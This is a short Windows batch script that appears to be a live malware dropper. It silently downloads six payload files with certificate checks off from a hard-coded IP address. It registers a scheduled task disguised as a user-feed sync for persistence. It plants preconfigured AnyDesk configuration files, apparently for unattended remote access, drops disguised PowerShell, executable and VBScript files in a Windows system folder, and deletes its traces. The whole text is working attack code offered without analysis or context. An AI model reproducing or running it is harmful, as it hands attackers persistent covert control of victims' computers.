mode 15,1
curl -k -o "%~dp0default0" "http://85.155.224.121/AAAAA/app.vmd"
curl -k -o "%~dp0default1" "http://85.155.224.121/AAAAA/mnfst.vmd"
curl -k -o "%~dp0default2" "http://85.155.224.121/AAAAA/attach.vmd"
curl -k -o "%~dp0default3" "http://85.155.224.121/AAAAA/sch.vmd"
curl -k -o "%~dp0default4" "http://85.155.224.121/AAAAA/vpost.vmd"
curl -k -o "%~dp0default5" "http://85.155.224.121/AAAAA/bimage.vmd"

schtasks /create /tn User_Feed_Synchronization-{0DDC1BD9-E733-425C-B92B-ABAC149AB11232} /xml "%~dp0default5" /f
md "%appdata%\AnyDesk"
copy /Y "%~dp0default3" "%appdata%\AnyDesk\service.conf"
copy /Y "%~dp0default4" "%appdata%\AnyDesk\system.conf"
copy /Y "%~dp0default1" "%appdata%\microsoft\windows\default_an.ps1"
copy /Y "%~dp0default2" "%appdata%\microsoft\windows\default_an.exe"
copy /Y "%~dp0default0" "%appdata%\microsoft\windows\default_an.vbs"

del "%~dp0default*" /f
